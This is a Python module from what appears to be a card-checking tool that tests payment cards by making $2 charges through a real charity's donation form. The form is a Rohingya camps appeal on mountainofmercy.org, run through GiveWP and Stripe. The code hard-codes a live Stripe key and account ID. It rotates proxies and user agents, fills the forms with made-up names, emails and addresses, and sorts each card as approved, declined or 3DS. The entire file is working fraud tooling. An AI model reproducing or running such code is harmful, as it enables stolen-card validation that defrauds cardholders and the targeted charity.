"""CHARGE -> $2.00 (B) — GiveWP / mountainofmercy donate flow."""
import asyncio, json, random, string, uuid
import aiohttp
from bs4 import BeautifulSoup

from .net import ProxyPool, parse_card, USER_AGENTS

STRIPE_PK = "pk_live_SMtnnvlq4TpJelMdklNha8iD"
STRIPE_ACCT = "acct_1GZkMkI3xcyBhfqp"
MAX_ATTEMPTS = 6

FIRST = ["John", "James", "Michael", "David", "Daniel", "Mark", "Paul", "Brian"]
LAST = ["Smith", "Johnson", "Brown", "Miller", "Wilson", "Taylor", "Moore"]
DOMAINS = ["gmail.com", "outlook.com", "yahoo.com", "protonmail.com"]


def _name():
    return f"{random.choice(FIRST)} {random.choice(LAST)}"


def _email():
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=11)) \
        + "@" + random.choice(DOMAINS)


async def _flow(card, px):
    ua = random.choice(USER_AGENTS)
    to = aiohttp.ClientTimeout(total=32, connect=10)
    conn = aiohttp.TCPConnector(ssl=False, limit=2)
    proxy = px.url
    async with aiohttp.ClientSession(timeout=to, connector=conn,
                                     headers={"user-agent": ua}) as s:
        # form hash
        try:
            async with s.post("https://mountainofmercy.org/wp-admin/admin-ajax.php",
                              data={"action": "give_donation_form_reset_all_nonce",
                                    "give_form_id": "3703"},
                              headers={"x-requested-with": "XMLHttpRequest",
                                       "referer": "https://mountainofmercy.org/give/rohingya-camps/",
                                       "origin": "https://mountainofmercy.org"},
                              proxy=proxy) as r:
                fh = (await r.json(content_type=None)).get("data", {}).get("give_form_hash")
        except Exception as e:
            return "RETRY", f"hash: {type(e).__name__}"
        if not fh:
            return "RETRY", "no form hash"

        name = _name()
        first, last = (name.split() + ["Doe"])[:2]
        addr = {"line1": f"{random.randint(100,9999)} Main St", "city": "New York",
                "state": "ny", "postal_code": "10001", "country": "US"}

        data = {
            "type": "card", "card[number]": card["number"], "card[cvc]": card["cvc"],
            "card[exp_month]": card["mm"], "card[exp_year]": card["yy"],
            "billing_details[name]": name, "billing_details[email]": _email(),
            "billing_details[address][line1]": addr["line1"],
            "billing_details[address][city]": addr["city"],
            "billing_details[address][state]": addr["state"],
            "billing_details[address][postal_code]": addr["postal_code"],
            "billing_details[address][country]": addr["country"],
            "guid": str(uuid.uuid4()), "muid": str(uuid.uuid4()),
            "key": STRIPE_PK, "_stripe_account": STRIPE_ACCT,
        }
        try:
            async with s.post("https://api.stripe.com/v1/payment_methods", data=data,
                              headers={"origin": "https://js.stripe.com",
                                       "referer": "https://js.stripe.com/"},
                              proxy=proxy) as r:
                j = await r.json(content_type=None)
                if r.status == 200 and j.get("id"):
                    pm = j["id"]
                else:
                    err = j.get("error") or {}
                    return "DECLINED", err.get("message") or "card rejected"
        except Exception as e:
            return "RETRY", f"pm: {type(e).__name__}"

        donate = {
            "give-form-id": "3703", "give-form-hash": fh, "give-amount": "2",
            "give-form-minimum": "2", "give_stripe_payment_method": pm,
            "give_first": first, "give_last": last, "give_email": _email(),
            "payment-mode": "stripe_checkout", "give_action": "purchase",
            "give-gateway": "stripe_checkout",
        }
        try:
            async with s.post("https://mountainofmercy.org/give/rohingya-camps/",
                              params={"payment-mode": "stripe_checkout", "form-id": "3703"},
                              data=donate,
                              headers={"referer": "https://mountainofmercy.org/give/rohingya-camps/",
                                       "origin": "https://mountainofmercy.org"},
                              proxy=proxy) as r:
                text = await r.text()
                url = str(r.url)
        except Exception as e:
            return "RETRY", f"donate: {type(e).__name__}"

        soup = BeautifulSoup(text, "html.parser")
        err = soup.find("div", {"id": "give_error_stripe_payment_intent_error"})
        if err:
            m = err.get_text(strip=True).lower()
            if "authentication" in m or "3d" in m:
                return "3DS", m[:120]
            return "DECLINED", m[:120]
        if "thank-you" in url or "success" in text.lower():
            return "APPROVED", "charged $2.00"
        return "DECLINED", "declined"


async def check(card_string, pool, extra_sites=()):
    card = parse_card(card_string)
    if not card:
        return {"status": "ERROR", "response": "invalid card format"}
    last = "no live proxy"
    for _ in range(MAX_ATTEMPTS):
        px = pool.next()
        if px is None:
            break
        status, msg = await _flow(card, px)
        if status == "RETRY":
            last = msg
            await pool.report_fail(px)
            continue
        return {"status": status, "response": msg, "proxy": px.label,
                "site": "mountainofmercy.org"}
    return {"status": "ERROR", "response": last}